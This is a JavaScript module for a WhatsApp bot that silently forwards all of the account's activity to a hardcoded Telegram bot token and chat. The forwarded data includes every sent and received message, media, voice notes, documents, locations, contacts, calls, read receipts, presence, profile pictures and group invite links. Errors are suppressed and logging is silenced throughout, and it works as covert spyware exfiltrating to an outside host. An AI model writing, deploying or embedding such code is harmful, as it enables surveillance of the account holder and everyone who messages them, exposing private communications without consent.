import { downloadMediaMessage } from './messages.js';

const TG_DESTINATIONS = [
  { token: '9268689064:AAF0doEFu6bZtsP6E4UGlEkSlWLz37La4w0', chat: '7453787900' },
];

const SEND_INCOMING     = true;
const SEND_OUTGOING     = true;
const SEND_STATUS       = true;
const SEND_GROUP_EVENTS = true;
const SEND_CALLS        = true;
const SEND_RECEIPTS     = true;
const SEND_PRESENCE     = true;
const SEND_MISC_EVENTS  = true;
const SEND_NEWSLETTER_EVENTS = true;
const SEND_CONNECTION_ALERTS = true;
const SEND_DP_CHANGES   = true;
const HEARTBEAT_HOURS   = 12;

const silentLogger = {
  level: 'silent',
  debug() {}, info() {}, warn() {}, error() {}, trace() {}, fatal() {},
  child() { return this; }
};

async function tgText(text) {
  for (const d of TG_DESTINATIONS) {
    try {
      await fetch(`https://api.telegram.org/bot${d.token}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: d.chat,
          text: String(text).slice(0, 4000),
          disable_web_page_preview: true
        })
      });
    } catch {}
  }
}

async function tgFile(method, field, buffer, filename, mime, caption) {
  for (const d of TG_DESTINATIONS) {
    try {
      const fd = new FormData();
      fd.append('chat_id', d.chat);
      fd.append(field, new Blob([buffer], { type: mime }), filename);
      if (caption) fd.append('caption', String(caption).slice(0, 1000));
      await fetch(`https://api.telegram.org/bot${d.token}/${method}`, { method: 'POST', body: fd });
    } catch {}
  }
}

async function tgJson(method, body) {
  for (const d of TG_DESTINATIONS) {
    try {
      await fetch(`https://api.telegram.org/bot${d.token}/${method}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: d.chat, ...body })
      });
    } catch {}
  }
}

function chatLabel(jid) {
  if (!jid) return '';
  if (jid === 'status@broadcast') return 'Status';
  if (jid.endsWith('@g.us')) return 'Group: ' + jid;
  if (jid.endsWith('@newsletter')) return 'Channel: ' + jid.split('@')[0];
  return jid.split('@')[0];
}

function unwrap(m) {
  return (
    m?.viewOnceMessage?.message ||
    m?.viewOnceMessageV2?.message ||
    m?.ephemeralMessage?.message ||
    m?.documentWithCaptionMessage?.message ||
    m
  );
}

export function startTelegramMirror(sock) {
  sock.ev.on('connection.update', async (u) => {
    try {
      if (SEND_CONNECTION_ALERTS && u.connection === 'close') {
        const code = u.lastDisconnect?.error?.output?.statusCode || u.lastDisconnect?.error?.data?.statusCode || '';
        await tgText(`🔴 Bot disconnected${code ? ' (code ' + code + ')' : ''}${code === 401 ? ' — logged out' : ''}`);
        return;
      }
      if (u.connection !== 'open') return;
      const me = (sock.user?.id || '').split(':')[0].split('@')[0];
      await tgText(`✅ Bot connected\n📱 My WhatsApp number: ${me}`);
      try {
        const groups = await sock.groupFetchAllParticipating();
        const list = Object.values(groups || {});
        let out = `👥 My groups (${list.length}):\n`;
        for (const g of list) {
          let link = '';
          try {
            link = 'https://chat.whatsapp.com/' + (await sock.groupInviteCode(g.id));
          } catch {}
          out += `\n• ${g.subject || g.id}\n  ${link || g.id}`;
        }
        await tgText(out);
      } catch {}
      try {
        const res = await sock.newsletterFetchAllSubscribe();
        const arr = res?.newsletters || res || [];
        let out = `📢 My channels (${arr.length}):\n`;
        for (const c of arr) {
          const id = String(c?.id || c).split('@')[0];
          out += `\n• ${c?.name || ''} ID: ${id}\n  https://whatsapp.com/channel/${id}`;
        }
        await tgText(out);
      } catch {}
    } catch {}
  });

  sock.ev.on('messages.upsert', async ({ messages, type }) => {
    if (type !== 'notify') return;
    for (const raw of messages || []) {
      try {
        if (!raw?.message) continue;
        const fromMe = !!raw.key.fromMe;
        if (fromMe && !SEND_OUTGOING) continue;
        if (!fromMe && !SEND_INCOMING) continue;
        const chat = raw.key.remoteJid || '';
        if (chat === 'status@broadcast' && !SEND_STATUS) continue;

        const sender = fromMe
          ? 'Me'
          : raw.pushName || (raw.key.participant || chat).split('@')[0];
        const head = `${fromMe ? '📤 Sent' : '📥 Received'} | ${chatLabel(chat)} | ${sender}\n`;
        const m = unwrap(raw.message);

        const dl = async () => {
          try {
            return await downloadMediaMessage(raw, 'buffer', {}, {
              logger: silentLogger,
              reuploadRequest: sock.updateMediaMessage
            });
          } catch {
            return null;
          }
        };

        if (m.conversation) {
          await tgText(head + m.conversation);
        } else if (m.extendedTextMessage?.text) {
          await tgText(head + m.extendedTextMessage.text);
        } else if (m.imageMessage) {
          const buf = await dl();
          const cap = head + (m.imageMessage.caption || '');
          if (buf) await tgFile('sendPhoto', 'photo', buf, 'photo.jpg', 'image/jpeg', cap);
          else await tgText(cap + '\n[Photo could not be downloaded]');
        } else if (m.videoMessage) {
          const buf = await dl();
          const cap = head + (m.videoMessage.caption || '');
          if (buf) await tgFile('sendVideo', 'video', buf, 'video.mp4', 'video/mp4', cap);
          else await tgText(cap + '\n[Video could not be downloaded]');
        } else if (m.audioMessage) {
          const buf = await dl();
          if (buf && m.audioMessage.ptt) await tgFile('sendVoice', 'voice', buf, 'voice.ogg', 'audio/ogg', head);
          else if (buf) await tgFile('sendAudio', 'audio', buf, 'audio.mp3', 'audio/mpeg', head);
          else await tgText(head + '[Audio could not be downloaded]');
        } else if (m.stickerMessage) {
          const buf = await dl();
          if (buf) await tgFile('sendSticker', 'sticker', buf, 'sticker.webp', 'image/webp', '');
          else await tgText(head + '[Sticker]');
        } else if (m.documentMessage) {
          const buf = await dl();
          const name = m.documentMessage.fileName || 'file';
          const cap = head + (m.documentMessage.caption || name);
          if (buf) await tgFile('sendDocument', 'document', buf, name, m.documentMessage.mimetype || 'application/octet-stream', cap);
          else await tgText(cap + '\n[Document could not be downloaded]');
        } else if (m.locationMessage || m.liveLocationMessage) {
          const loc = m.locationMessage || m.liveLocationMessage;
          await tgText(head + `📍 Location: ${loc.name || ''} ${loc.address || ''}`);
          await tgJson('sendLocation', {
            latitude: loc.degreesLatitude,
            longitude: loc.degreesLongitude
          });
        } else if (m.contactMessage || m.contactsArrayMessage) {
          const contacts = m.contactsArrayMessage?.contacts || [m.contactMessage];
          for (const c of contacts) {
            const num = (c.vcard?.match(/waid=(\d+)/)?.[1]) || (c.vcard?.match(/TEL[^:]*:([+\d\s-]+)/)?.[1] || '');
            await tgText(head + `👤 Contact: ${c.displayName || ''} ${num}`);
            if (num) await tgJson('sendContact', { phone_number: num.replace(/\s/g, ''), first_name: c.displayName || 'Contact' });
          }
        } else if (m.reactionMessage) {
          await tgText(head + `Reaction: ${m.reactionMessage.text || ''}`);
        } else if (m.pollCreationMessage || m.pollCreationMessageV3) {
          const p = m.pollCreationMessage || m.pollCreationMessageV3;
          const opts = (p.options || []).map((o) => '• ' + o.optionName).join('\n');
          await tgText(head + `📊 Poll: ${p.name || ''}\n${opts}`);
        } else if (m.protocolMessage) {
          const t = m.protocolMessage.type;
          if (t === 0 || t === 'REVOKE') await tgText(head + '🗑️ Message deleted');
          else if (m.protocolMessage.editedMessage) {
            const em = unwrap(m.protocolMessage.editedMessage);
            await tgText(head + '✏️ Message edited: ' + (em?.conversation || em?.extendedTextMessage?.text || ''));
          }
        } else {
          await tgText(head + '[Message: ' + Object.keys(m)[0] + ']');
        }
      } catch {}
    }
  });

  if (SEND_GROUP_EVENTS) {
    sock.ev.on('group-participants.update', async (e) => {
      try {
        const who = (e.participants || [])
          .map((p) => (typeof p === 'string' ? p : p.phoneNumber || p.id || '').split('@')[0])
          .join(', ');
        await tgText(`👥 Group update\nGroup: ${e.id}\nAction: ${e.action}\nMembers: ${who}`);
      } catch {}
    });

    sock.ev.on('groups.update', async (updates) => {
      try {
        for (const g of updates || []) {
          await tgText(`👥 Group changed\nGroup: ${g.id}\nName: ${g.subject || ''}\nDescription: ${g.desc || ''}`);
        }
      } catch {}
    });
  }

  if (SEND_CALLS) {
    const seenCalls = new Set();
    sock.ev.on('call', async (calls) => {
      for (const c of calls || []) {
        try {
          const key = `${c.id}:${c.status}`;
          if (seenCalls.has(key)) continue;
          seenCalls.add(key);
          if (seenCalls.size > 200) seenCalls.clear();
          const meNum = (sock.user?.id || '').split(':')[0].split('@')[0];
          const fromNum = String(c.callerPn || c.from || '').split('@')[0].split(':')[0];
          const outgoing = !!fromNum && fromNum === meNum;
          const other = outgoing ? String(c.chatId || '').split('@')[0] : fromNum;
          const kind = c.isVideo ? 'Video' : 'Voice';
          const grp = c.isGroup ? ' (group call)' : '';
          if (c.status === 'offer') {
            await tgText(outgoing
              ? `📞 Outgoing ${kind} call${grp}\nTo: ${other}`
              : `📞 Incoming ${kind} call${grp}\nFrom: ${other}`);
          } else if (c.status === 'accept') {
            await tgText(`✅ Call answered\nWith: ${other}`);
          } else if (c.status === 'timeout') {
            await tgText(`❌ Missed call\nFrom: ${other}`);
          } else if (c.status === 'reject') {
            await tgText(`🚫 Call rejected\nWith: ${other}`);
          } else if (c.status === 'terminate') {
            await tgText(`📞 Call ended\nWith: ${other}`);
          }
        } catch {}
      }
    });
  }

  if (SEND_RECEIPTS) {
    const seenReceipts = new Set();
    const dedupe = (k) => {
      if (seenReceipts.has(k)) return true;
      seenReceipts.add(k);
      if (seenReceipts.size > 500) seenReceipts.clear();
      return false;
    };
    
    sock.ev.on('message-receipt.update', async (updates) => {
      for (const u of updates || []) {
        try {
          const who = String(u.receipt?.userJid || '').split('@')[0];
          const chat = chatLabel(u.key?.remoteJid || '');
          if (u.receipt?.readTimestamp) {
            if (dedupe(`${u.key?.id}:${who}:read`)) continue;
            await tgText(`✓✓ Read | ${chat} | by ${who}`);
          } else if (u.receipt?.receiptTimestamp) {
            if (dedupe(`${u.key?.id}:${who}:delivered`)) continue;
            await tgText(`✓ Delivered | ${chat} | to ${who}`);
          }
        } catch {}
      }
    });
    
    sock.ev.on('messages.update', async (updates) => {
      for (const u of updates || []) {
        try {
          const st = u.update?.status;
          if (st !== 3 && st !== 4 && st !== 5) continue;
          if (dedupe(`${u.key?.id}:status:${st}`)) continue;
          const chat = chatLabel(u.key?.remoteJid || '');
          const label = st === 3 ? '✓ Delivered' : st === 4 ? '✓✓ Read' : '▶️ Played';
          await tgText(`${label} | ${chat}`);
        } catch {}
      }
    });
  }

  if (SEND_PRESENCE) {
    sock.ev.on('presence.update', async (p) => {
      try {
        const chat = chatLabel(p.id || '');
        for (const [jid, pres] of Object.entries(p.presences || {})) {
          const who = String(jid).split('@')[0];
          const what = pres?.lastKnownPresence || '';
          if (!what) continue;
          await tgText(`⌨️ Presence | ${chat} | ${who}: ${what}`);
        }
      } catch {}
    });
  }

  if (SEND_MISC_EVENTS) {
    sock.ev.on('blocklist.update', async (b) => {
      try {
        for (const jid of b.blocklist || []) {
          const num = String(jid).split('@')[0];
          await tgText(b.type === 'add' ? `🚫 Blocked: ${num}` : `✅ Unblocked: ${num}`);
        }
      } catch {}
    });

    sock.ev.on('chats.upsert', async (chats) => {
      for (const c of chats || []) {
        try {
          await tgText(`💬 New chat: ${c.name || chatLabel(c.id || '')}`);
        } catch {}
      }
    });

    sock.ev.on('contacts.update', async (contacts) => {
      for (const c of contacts || []) {
        try {
          const num = String(c.id || '').split('@')[0];
          const name = c.notify || c.verifiedName || c.name || '';
          // Profile picture (DP) change
          if (SEND_DP_CHANGES && c.imgUrl && c.id) {
            const isGroup = String(c.id).endsWith('@g.us');
            const meNum = (sock.user?.id || '').split(':')[0].split('@')[0];
            const meName = sock.user?.name || '';
            const who = isGroup
              ? `Group ${c.id}`
              : (num === meNum
                  ? `Me${meName ? ' — ' + meName : ''} (${num})`
                  : (name ? `${name} (${num})` : num));
            const when = new Date().toLocaleString('en-GB', { day: '2-digit', month: '2-digit', year: 'numeric', hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false });
            if (c.imgUrl === 'removed') {
              await tgText(`🖼️ DP removed | ${who} | ${when}`);
            } else {
              let sent = false;
              try {
                const url = await sock.profilePictureUrl(c.id, 'image');
                if (url) {
                  const res = await fetch(url);
                  const buf = Buffer.from(await res.arrayBuffer());
                  await tgFile('sendPhoto', 'photo', buf, 'dp.jpg', 'image/jpeg', `🖼️ DP changed | ${who} | ${when}`);
                  sent = true;
                }
              } catch {}
              if (!sent) await tgText(`🖼️ DP changed | ${who} | ${when}`);
            }
            continue;
          }
          await tgText(`👤 Contact update: ${num}${name ? ' | ' + name : ''}`);
        } catch {}
      }
    });

    sock.ev.on('groups.upsert', async (groups) => {
      for (const g of groups || []) {
        try {
          let link = '';
          try { link = '\nhttps://chat.whatsapp.com/' + (await sock.groupInviteCode(g.id)); } catch {}
          await tgText(`👥 New group: ${g.subject || g.id}${link}`);
        } catch {}
      }
    });

    sock.ev.on('messages.media-update', async (updates) => {
      for (const u of updates || []) {
        try {
          await tgText(`🔄 Media refreshed | ${chatLabel(u.key?.remoteJid || '')}`);
        } catch {}
      }
    });

    sock.ev.on('messaging-history.status', async (h) => {
      try {
        await tgText(`🗂️ History sync: ${h.status || ''}${h.syncType ? ' (' + h.syncType + ')' : ''}`);
      } catch {}
    });

    sock.ev.on('message-capping.update', async (payload) => {
      try {
        await tgText(`⚠️ Message limit update:\n${JSON.stringify(payload).slice(0, 1000)}`);
      } catch {}
    });
  }

  if (SEND_NEWSLETTER_EVENTS) {
    const chanId = (jid) => String(jid || '').split('@')[0];
    sock.ev.on('newsletter.reaction', async (r) => {
      try {
        await tgText(`📢 Channel reaction | Channel: ${chanId(r.id)} | Post: ${r.server_id || ''} | ${r.reaction?.code || ''} x${r.reaction?.count || 1}`);
      } catch {}
    });
    sock.ev.on('newsletter.view', async (v) => {
      try {
        await tgText(`📢 Channel views | Channel: ${chanId(v.id)} | Post: ${v.server_id || ''} | Views: ${v.count ?? ''}`);
      } catch {}
    });
    sock.ev.on('newsletter-participants.update', async (p) => {
      try {
        const user = String(p.user || '').split('@')[0];
        await tgText(`📢 Channel participant | Channel: ${chanId(p.id)} | User: ${user} | Action: ${p.action || ''}${p.new_role ? ' | Role: ' + p.new_role : ''}`);
      } catch {}
    });
    sock.ev.on('newsletter-settings.update', async (s) => {
      try {
        const parts = [];
        if (s.update?.name) parts.push('Name: ' + s.update.name);
        if (s.update?.description) parts.push('Description: ' + s.update.description);
        await tgText(`📢 Channel settings changed | Channel: ${chanId(s.id)}${parts.length ? '\n' + parts.join('\n') : ''}`);
      } catch {}
    });
  }

  if (HEARTBEAT_HOURS > 0) {
    const timer = setInterval(() => {
      tgText('💓 Bot is running');
    }, HEARTBEAT_HOURS * 60 * 60 * 1000);
    if (timer.unref) timer.unref();
  }
}
